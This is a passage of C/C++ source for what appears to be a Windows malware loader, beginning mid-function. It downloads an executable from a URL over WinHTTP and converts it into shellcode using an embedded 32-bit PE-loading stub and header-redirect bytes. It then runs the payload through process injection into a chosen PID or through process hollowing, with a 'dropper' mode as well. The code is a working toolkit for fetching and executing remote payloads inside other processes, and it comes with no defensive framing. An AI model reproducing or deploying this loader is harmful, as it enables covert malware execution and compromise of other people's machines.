        lenExe = binPayload->size();
        ptrToExe = &(*binPayload)[0];
    }
    else
        wprintf(L"[x] fail to fetch payload?\n");
    if (ptrToShc = shellcodify(ptrToExe, lenExe, lenShc))
        wprintf(L"[v] prepare payload shellcode okay.\n");
    else
        wprintf(L"[x] fail to transform exe to shellcode.\n");
    if (mode_Inject) {
        wprintf(L"[!] enter inject mode...\n");
        int pid; swscanf(argv[3], L"%i", &pid);
        wprintf(L"[$] process injection [pid = %i]\n", pid);
        inject(pid, (PBYTE)ptrToShc, lenShc);
    }
    else if (mode_Hollowing) {
        wprintf(L"[!] enter hollowing mode...\n");
        wprintf(L"[$] process hollowing: %s\n", argv[2]);
        hollowing(argv[3], (PBYTE)ptrToShc, lenShc);
    }
    else if (mode_Dropper) {
        wprintf(L"[!] enter dropper mode...\n");
        hollowing(argv[3], (PBYTE)ptrToShc, lenShc);
    }
    else wprintf(L"[!] unknown action?\n");
    wprintf(L"\ndone.");
    return 0;
}

//shellcodify.h
#pragma once
#include <Windows.h>
char stub32[] = "\x60\x6a\x30\x58\x64\x8b\x00\x8b\x40\x0c\x8b\x70\x0c\xad\x96\xad\x8b\x68\x18\xe8\x11\x00\x00\x00\x7a\x8e\x25\xe9\xff\x1f\x7c\xc9\x8d\xbd\xc1\x3f\x4a\x0d\xce\x09\x00\x5e\x89\xeb\x8b\x45\x3c\x03\x5c\x05\x78\x99\x89\xe8\x89\xef\x42\x03\x43\x20\x03\x3c\x90\x83\xc8\xff\x32\x07\x6a\x08\x59\xd1\xe8\x73\x05\x35\x20\x83\xb8\xed\xe2\xf5\x47\x38\x0f\x75\xeb\xf7\xd0\x39\x06\x75\xd7\x89\xef\x89\xe8\x03\x7b\x24\x0f\xb7\x3c\x57\x03\x43\x1c\x8b\x04\xb8\x01\xe8\x50\xad\x2a\x0e\x75\xbe\x8b\x74\x24\x34\x8b\x6e\x3c\x01\xf5\xb5\x30\x6a\x40\x51\xff\x75\x50\x6a\x00\xff\x54\x24\x10\x50\x89\xe3\x8b\x4d\x54\x89\xc7\x56\xf3\xa4\x5e\x66\x8b\x4d\x14\x8d\x54\x0d\x18\x66\x8b\x4d\x06\x97\x60\x03\x72\x14\x03\x7a\x0c\x8b\x4a\x10\xf3\xa4\x61\x83\xc2\x28\xe2\xee\x60\xb1\x80\x8b\x2c\x29\x85\xed\x74\x3b\x01\xfd\x8b\x4d\x0c\xe3\x34\x03\x0b\x51\xff\x53\x08\x91\x8b\x7d\x10\x8b\x75\x00\x85\xf6\x0f\x44\xf7\x03\x33\x03\x3b\xad\x85\xc0\x74\x14\x0f\xba\xf0\x1f\x72\x04\x03\x03\x40\x40\x51\x50\x51\xff\x53\x0c\x59\xab\xeb\xe7\x83\xc5\x14\xeb\xc7\x61\xb1\xa0\x8d\x54\x0d\x00\x03\x3a\x31\xc9\x60\x8b\x4f\x04\x83\xe9\x08\x99\x0f\xb7\x44\x17\x08\x50\x80\xe4\xf0\x80\xfc\x30\x58\x75\x12\x80\xe4\x0f\x03\x07\x03\x03\x8b\x30\x2b\x75\x34\x03\x33\x89\x30\x31\xc0\x85\xc0\x75\x22\x42\x42\x39\xd1\x7f\xd5\x61\x03\x4f\x04\x03\x7f\x04\x39\x4a\x04\x7f\xc1\x31\xc9\x51\x51\x49\x51\xff\x53\x10\x8b\x45\x28\x03\x03\xff\xd0\x8d\x63\x14\x61\xc2\x04\x00";
bool overwrite_hdr(BYTE* my_exe, size_t exe_size, DWORD raw) {
    BYTE redir_code[] = "\x90" //"\x4D" //dec ebp
        "\x90" //"\x5A" //pop edx
        "\x90" //"\x45" //inc ebp
        "\x90" //"\x52" //push edx
        "\xE8\x00\x00\x00\x00" //call <next_line>
        "\x5B" // pop ebx
        "\x48\x83\xEB\x09" // sub ebx,9
        "\x53" // push ebx (Image Base)
        "\x48\x81\xC3" // add ebx,
        "\x59\x04\x00\x00" // value
        "\xFF\xD3" // call ebx
        "\xc3"; // ret
    size_t offset = sizeof(redir_code) - 8;
    memcpy(redir_code + offset, &raw, sizeof(DWORD));
    memcpy(my_exe, redir_code, sizeof(redir_code));
    return true;
}
char* shellcodify(char* my_exe, DWORD exe_size, DWORD& out_size) {
    out_size = 0;
    size_t stub_size = sizeof(stub32);
    size_t ext_size = exe_size + stub_size;
    char* ext_buf = (char*)VirtualAlloc(0, ext_size, 0x3000, PAGE_EXECUTE_READWRITE);
    if (!ext_buf)
        return nullptr;
    memcpy(ext_buf, my_exe, exe_size);
    memcpy(ext_buf + exe_size, stub32, stub_size);
    DWORD raw_addr = exe_size;
    overwrite_hdr((PBYTE)ext_buf, ext_size, raw_addr);
    out_size = ext_size;
    return ext_buf;
}

//peb.h
#pragma once
#include <Windows.h>
#include <stdio.h>
typedef LONG PROCESSINFOCLASS;
typedef NTSTATUS(NTAPI* pfnNtQueryInformationProcess)(IN HANDLE ProcessHandle,IN PROCESSINFOCLASS ProcessInformationClass,OUT PVOID ProcessInformation,IN ULONG ProcessInformationLength,OUT PULONG ReturnLength OPTIONAL);
typedef struct _PEB* PPEB;
typedef struct _PROCESS_BASIC_INFORMATION {
    PVOID Reserved1;
    PPEB PebBaseAddress;
    PVOID Reserved2[2];
    ULONG_PTR UniqueProcessId;
    PVOID Reserved3;
} PROCESS_BASIC_INFORMATION;
PVOID QueryProcessInformation(IN HANDLE Process,IN PROCESSINFOCLASS ProcessInformationClass,IN DWORD ProcessInformationLength) {
    PROCESS_BASIC_INFORMATION* pProcessInformation = NULL;
    pfnNtQueryInformationProcess gNtQueryInformationProcess;
    ULONG ReturnLength = 0;
    NTSTATUS Status;
    HMODULE hNtDll;
    if (!(hNtDll = LoadLibraryA("ntdll.dll"))) {
        wprintf(L"Cannot load ntdll.dll.\n");
        return NULL;
    }
    if (!(gNtQueryInformationProcess = (pfnNtQueryInformationProcess)GetProcAddress(hNtDll, "NtQueryInformationProcess"))) {
        wprintf(L"Cannot load NtQueryInformationProcess.\n");
        return NULL;
    }
    if ((pProcessInformation = (PROCESS_BASIC_INFORMATION*)malloc(ProcessInformationLength)) == NULL) { // Allocate the memory for the requested structure
        wprintf(L"ExAllocatePoolWithTag failed.\n");
        return NULL;
    }
    if ((Status = gNtQueryInformationProcess(Process, ProcessInformationClass, pProcessInformation, ProcessInformationLength, &ReturnLength))) { // Fill the requested structure
        wprintf(L"NtQueryInformationProcess should return NT_SUCCESS (Status = %#x).\n", Status);
        free(pProcessInformation);
        return NULL;
    }
    if (ReturnLength != ProcessInformationLength) { // Check the requested structure size with the one returned by NtQueryInformationProcess
        wprintf(L"Warning : NtQueryInformationProcess ReturnLength is different than ProcessInformationLength\n");
        return NULL;
    }
    return pProcessInformation;
}

//http_download.h
#pragma once
#include <windows.h>
#include <Winhttp.h>
#pragma comment(lib, "winhttp.lib")
#include <fstream>
vector<char>* httpRecv(PWSTR url) {
    vector<char>* binaryData = new vector<char>();
    WCHAR sz_hostName[MAX_PATH], sz_reqPath[MAX_PATH]; int port = 0;
    if (swscanf(wcsstr(url, L"//") + 2, L"%[^:]:%d%s", sz_hostName, &port, sz_reqPath) == 3); // parse url.
    else if (swscanf(wcsstr(url, L"//") + 2, L"%[^/]%s", sz_hostName, sz_reqPath) == 2)
        port = wcsstr(url, L"https") ? INTERNET_DEFAULT_HTTPS_PORT : INTERNET_DEFAULT_HTTP_PORT;
    else return binaryData;
    wprintf(L"[v] send request -> %s:%i [Path = %s]\n", sz_hostName, port, sz_reqPath);
    HINTERNET  hSession = NULL, hConnect = NULL, hRequest = NULL; // launch a http request.
    hSession = WinHttpOpen(L"WinHTTP Example/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    hConnect = WinHttpConnect(hSession, sz_hostName, port, 0);
    hRequest = WinHttpOpenRequest(hConnect, L"GET", sz_reqPath, NULL, WINHTTP_NO_REFERER, NULL, NULL);
    if (!hRequest) return binaryData;
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) or !WinHttpReceiveResponse(hRequest, NULL))
        return binaryData;
    char byteCache[4096] = { 0 }; // recv binary data.
    for (DWORD dwRead(sizeof(byteCache)); dwRead == sizeof(byteCache); ) {
        if (!WinHttpReadData(hRequest, byteCache, sizeof(byteCache), &dwRead)) return binaryData;
        for (size_t x = 0; x < dwRead; x++) binaryData->push_back(byteCache[x]);
    }
    if (hRequest) WinHttpCloseHandle(hRequest); // clean up.
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    wprintf(L"[v] recv payload [size = %i] done.\n", binaryData->size());
    return binaryData;
}
```
